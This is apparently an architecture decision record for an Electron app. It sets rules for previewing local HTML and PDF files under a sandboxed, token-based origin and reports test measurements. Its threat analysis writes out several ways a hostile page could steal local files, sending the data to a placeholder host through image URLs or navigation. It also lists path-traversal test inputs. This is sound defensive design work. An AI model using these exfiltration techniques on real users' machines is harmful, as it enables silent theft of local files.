# 0112. The web tab previews a local .html or .pdf from a token origin that main mints, and an HTML preview runs as an opaque origin, the way Chromium runs file://

- Status: accepted (2026-12-14). devil: PROCEED-WITH-CONDITIONS LP1–LP24 (2026-12-14). Amends ADR 0111 (BD2, BD3, BD4, BD14, BM1, WM1, the subframe rule). Amended by ADR 0117 (a token gains refresh(token, byTab); HL4–HL9).
- Date: 2026-12-14
- Deciders: devil (ruling); the desktop builder (apps/osionos-electron) and the editor-client builder (osionos `src/editor-client/`) live with it.
- Id note: ADR 0063 also uses LP1–LP24. Cite these as "ADR 0112 LPn".

## Context

- Today a `.pdf` shows "Binary or not UTF-8, not opened" (`src/editor-client/FileView.tsx:278`), and an `.html` opens as source text.
- The web tab loads only through `load()` (`desktop-browser.js:36-45`). `load()` admits `isBrowsableUrl` only, which is http(s) (`desktop-browser-url.js:24-28`). An address typed with any other scheme gets "refused-scheme" (`readAddress`, `:51`).
- The view's subframe rule is `isBrowsableUrl || INERT_FRAME` (`desktop-browser-view.js:10,35`). The PDF viewer's `chrome-extension://mhjf…/index.html` frame is refused today, so an https PDF shows blank.
- The request filter reads a non-network scheme as having no host (`desktop-browser-partition.js:20-27`). It never cancels a request for `asap-preview:`. A preview page counts as a public asker: `isOwnNetwork(null)` is false (`desktop-browser-network.js:39`). So BM1 already stops a preview page's subresource requests to the LAN.
- `moveAllowed` reads the host of any scheme, with no scheme check (`desktop-browser-view.js:18-33`). `openUrl` adds the opened hostname to the owner hosts (`desktop-browser.js:184`). A token reached through `openUrl` gets resolved, and a search-domain wildcard can resolve it to a private address. The token would then become an owner host, and a hostile preview could move the tab onto the LAN.
- Downloads are cancelled on the partition (`desktop-browser-partition.js:84-87`, BD15).
- Spike 2026-12-14, Electron 44.8.0, Linux, sandbox on (`/mnt/storage/dlesieur/scratch/pdf-spike/app/main.js`):
  - a privileged `asap-preview` scheme served by `ses.protocol.handle` renders a PDF in Chromium's viewer;
  - the frames are the PDF, the viewer extension's `index.html`, then the PDF again;
  - a local HTML file with relative CSS, SVG and script renders, with origin `asap-preview://f1`.
  - Not measured: the real partition's handlers and filters, a CSP `sandbox` header on a custom scheme, macOS, Windows, print, and range requests.
  - The spike's handler does `path.join(SITE, decodeURIComponent(pathname))`, which allows path traversal. It must not be copied.

### Refutations of the offered CSP options

- **(a) none.** A downloaded `evil.html` in `~/Downloads` can run `fetch('secret.txt')` against its own origin and send the result out. This is a working exfiltration path.
- **(b) `connect-src 'self'; form-action 'none'`.** `fetch('secret.txt')` is same-origin and allowed. The result then leaves through `new Image().src='https://x/?d='+data`, because `img-src` is not governed. Still a leak.
- **(c) `default-src 'self' 'unsafe-inline'`.** Same-origin reads are still allowed. The data then leaves through `location='https://x/?d='+data`, because top navigation is outside `default-src` and Chromium does not ship `navigate-to`. Still a leak, and every page that uses a CDN breaks.
- **Sec-Fetch-Dest filtering** (serve only image, script and style). Same-origin `<img>` plus a canvas gives `toDataURL` on the pixels. A same-origin `<script src=secret.txt>` exposes its error text. A same-origin stylesheet exposes its `cssRules`. All three leak.
- **Chromium's file:// model**: each file is an opaque origin. Sibling files load as no-cors subresources but cannot be read: fetch/XHR is blocked, the canvas is tainted, script errors are sanitised, `cssRules` throws, and there is no storage. A response header `Content-Security-Policy: sandbox …` without `allow-same-origin` gives the same model and keeps the URL, so relative subresources still resolve. This is the ruling.

## Decision

The plan is accepted with the conditions below. An HTML preview runs in a sandboxed opaque origin. A PDF preview runs in the viewer under the token origin. Tokens live in main's memory only, and every guard of ADR 0111 stays fail-closed.

## Conditions (acceptance criteria)

### Origin and serving

- **LP1**: every response except `application/pdf` carries `Content-Security-Policy: sandbox allow-scripts allow-forms`, with no `allow-same-origin`, `allow-popups` or `allow-top-navigation*`. Every response also carries `X-Content-Type-Options: nosniff` and `Cache-Control: no-store`. This mirrors file://, and it answers the storage question too: an opaque origin has no localStorage, IndexedDB or cookies. Options (a), (b), (c) and Sec-Fetch-Dest filtering are rejected (Context).
- **LP2**: only the extension `.pdf`, compared lowercase, maps to `application/pdf`, and only that type is exempt from the sandbox header. The sandbox flag blocks the viewer plugin. A `.pdf` file whose bytes are HTML renders as a failed PDF, never as a document; a test pins this.
- **LP3** (spike U-P1, Linux before merge): served by the real handler, one page proves each of these:
  - `self.origin === "null"`;
  - `fetch('sibling.txt')` rejects;
  - a sibling `<img>` renders and `canvas.toDataURL()` throws `SecurityError`;
  - `localStorage` throws;
  - relative CSS, SVG and a classic script still load.

  If any check fails, HTML preview is blocked and PDF may ship alone.
- **LP4**: the handler checks, in this order:
  1. the method is GET or HEAD, otherwise 405;
  2. the token is live, otherwise 404 (the same body as a missing file);
  3. the path is decoded once; it is refused when it contains `%2f`, `%5c`, `\`, NUL or a `..` segment;
  4. the path is joined under the folder's realpath, and the result's realpath must be the folder or start with folder plus separator;
  5. the file is opened and passes `fstat`; it must be a regular file whose dev and ino equal those from the realpath `stat`, so a TOCTOU symlink swap fails;
  6. the body is streamed with `Content-Length` and never buffered whole; above 512 MiB the answer is 413;
  7. a directory answers 404 and nothing is listed;
  8. the type comes from a fixed extension table; an unknown type is `application/octet-stream`, which ends in the existing download cancel.

  Each refusal has a test, including `%2e%2e`, an encoded slash, a symlink out of the subtree, a FIFO and `/dev/zero` through a symlink.
- **LP5**: the scope is the subtree of the folder that holds the file, as planned. Ship this line with it: `Caveat: a page whose assets sit in a parent folder (../css) gets 404; hidden files inside the subtree are served but unreadable by the page (LP1).`
- **LP6**: the scheme is registered with `standard` and `secure`. `stream` and `supportFetchAPI` are added only if LP16 shows the viewer needs them. `corsEnabled`, `bypassCSP` and `allowServiceWorkers` are never set. A test pins the privilege object.
- **LP7**: the handler is registered on the web-tab partition inside `openPartition`, never at start; WM1 holds, and the static scheme registration is not a partition. A test shows the app's default session and the files frame's session answer no `asap-preview:` URL.

### Token

- **LP8**: the token has 128 random bits from `crypto.randomBytes`. It is written as a letter prefix plus lowercase base32, so it can never parse as an IP. A test mints 10 000 tokens and asserts `isOwnNetwork(new URL(u).hostname) === false` for each. The preview path never calls `network.addOwnerHost` or `resolveHost` (Context: `desktop-browser.js:184` with `desktop-browser-view.js:31-33`).
- **LP9**: a token is bound to the first web-tab id that opens it. An unbound token dies 60 s after it is minted. A bound token dies when its tab closes or the app quits, not when a WM3 or BD17 placeholder replaces the view. At most 64 tokens live at once; the oldest unbound token goes first. When a token dies, main calls `clearStorageData({ origin })` for its origin.
- **LP10**: a restored tab with an `asap-preview:` URL never loads it. It shows "This preview ended. Open the file again from the Explorer." Tokens are never persisted and are never minted again from the tab. This amends BD14 for preview tabs.

### Mint and messages

- **LP11**: the new `hostFsApi` op `preview` takes exactly `{root, rel}` and reuses the `isRoot` / `isFsRel` checks. It serves local roots only; machine and ssh roots are refused in rev 1. The target must be a regular file whose realpath is inside the root, with extension `.html`, `.htm` or `.pdf`. The answer holds the URL only, never an absolute path (F1). The existing unknown-op test still passes.
- **LP12**: the `editorFrameProtocol` validator admits the new frame→page message only when its URL matches the token grammar `^asap-preview://<prefix><base32>/` and has no userinfo, query or fragment.
- **LP13**: the page opens a preview through a new IPC, `openPreview(tabId, url)`, sent only from the main window's top frame (`senderAllowed`). The address bar and search paths are unchanged: a typed `asap-preview:` gets "refused-scheme", and a test pins it.

### Gates (amends 0111)

- **LP14 (BD3)**: `load()` admits `isBrowsableUrl(url) || isPreviewUrl(url, tab.id)`. `isPreviewUrl` means a live token bound to this tab, or an unbound token, which then binds. `load()` stays the only `loadURL`, and the BD3 source test still passes.
- **LP15 (BD2)**: `will-navigate`, `will-frame-navigate` and `will-redirect` admit an `asap-preview:` target only when the tab's committed top URL has the same token. `setWindowOpenHandler` never loads `asap-preview:`. The token must be the same, not just the scheme. Tests: an https page with the token in hand tries a link, a form, `location=`, an iframe and a 302 to the preview URL, and each is refused.
- **LP16 (spike U-P2, under the real `openPartition` and view guards)**:
  - an `asap-preview` PDF renders, and so does an https PDF;
  - a PDF of 50 MB or more renders (range requests);
  - the viewer's download button ends as "blocked: download" without hanging the viewer;
  - print does not freeze the main window;
  - a PDF the owner opened from the LAN is recorded as it behaves. It is expected to fail, because the extension frame is a public asker; that is accepted fail-closed, with a Caveat.

  If print holds the app on an OS, PDF is blocked on that OS.
- **LP17 (BM1)**: the request filter cancels any request for `asap-preview://T` unless the asking frame's top URL is `asap-preview://T`. A destroyed frame cancels. An https tab in the same partition therefore cannot use a leaked token even as a no-cors image. A test pins that BM1 still holds for previews: a preview page's request to `127.0.0.1` or `192.168.x` is cancelled, and its navigation to the LAN is refused.
- **LP18 (subframe rule)**: a frame whose raw URL starts with `chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/` is admitted only as a subframe whose parent frame is itself admitted (http(s), or a same-token preview). This covers both http(s) PDFs and preview PDFs, as the owner asked (plan point 6). No other extension id is admitted, and the viewer is never admitted as a main frame.
- **LP19 (BD15)**: downloads stay cancelled. Turning on the viewer's save would write to the owner's disk, and that needs its own ruling. A preview's file is already on disk.
- **LP20 (BD6)**: `.pdf` opens as a preview only where `webTabFor` is true. With a remote profile or `no-sandbox`, the binary notice stays.
- **LP21**: WB6 holds: no `shell.openPath`, and `openExternal` only at the sites already named. `test/host-fs-actions.test.js` passes unchanged.

### Scope and record

- **LP22**: rev 1 previews `.html`, `.htm` and `.pdf` only. Images are out until asked for again; each is a row in the type table, and any script-capable type such as SVG gets LP1.
- **LP23**: HTML preview ships these Caveats in code and in the release notes:
  - it is an opaque origin like file://, so pages that use localStorage, fetch local JSON or load module scripts break;
  - the page can reach the public internet as any browser page can, and can tell its author that it was opened.
- **LP24 (BM4)**: the packaged smoke on macOS and Windows repeats LP3, LP16 and LP17 before the feature is on for that OS. Linux alone is not a release for the others.

## Alternatives and their cost

- A separate in-memory partition for previews means a second hardened partition and a second process (WM5 memory), and a tab that navigates from a preview to https would keep the wrong partition. LP1 already leaves no per-origin storage for HTML, and LP9 clears PDF origins, so this was rejected.
- Serving the exact file only would break every multi-file page. The opaque origin gives the same confidentiality without that breakage.
- `shell.openPath` to the system viewer is refused by WB6, and it hands an untrusted file to an outside program.

## Consequences

- Risk: blast radius 3, reversibility 2, cost on failure 4 (silent exfiltration of local files), confidence 4 (LP3 and LP16 unmeasured). Worst: cost on failure, tied with confidence.
- ADR 0111 gets an "Amended by 0112" line naming BD2, BD3, BD4 (the partition now has one handler, `asap-preview`, and still no `app` handler), BD14, BM1, WM1 and the subframe rule.
- The fact that would reopen LP1: a measurement that a CSP `sandbox` header from `protocol.handle` does not make the origin opaque on some OS (LP3 or LP24). That OS then loses HTML preview; it does not get a weaker CSP.

## Spike U-P1, measured 2026-12-14 (Linux x64, Electron 44.8.0, sandbox on)

Harness `/mnt/storage/dlesieur/scratch/pdf-spike/app/main.js`: a sandboxed `WebContentsView`, no preload, no
`plugins` flag; scheme `asap-preview` registered `standard` + `secure` only; `ses.protocol.handle` adds
`Content-Security-Policy: sandbox allow-scripts allow-forms` and `nosniff` to every non-PDF response.

| Probe (page `probe.html` beside `secret.txt`, `style.css`, `pic.svg`, `probe.js`) | Result |
| --- | --- |
| `self.origin` | `"null"` (`location.origin` still prints `asap-preview://f1`) |
| `fetch("secret.txt")` | rejected |
| `localStorage.setItem` | throws |
| canvas `getImageData` after drawing the sibling SVG | throws |
| relative CSS / SVG `<img>` / external script | applied / loaded / ran |
| `asap-preview://f1/doc.pdf` (no sandbox header) | Chromium PDF viewer renders; frames: the PDF, `chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/index.html`, the PDF |

LP3 holds on Linux. LP6: the viewer needs neither `stream` nor `supportFetchAPI` for a small PDF; LP16
(large PDF, real guards, print, download) and LP24 (macOS, Windows) are still to measure.
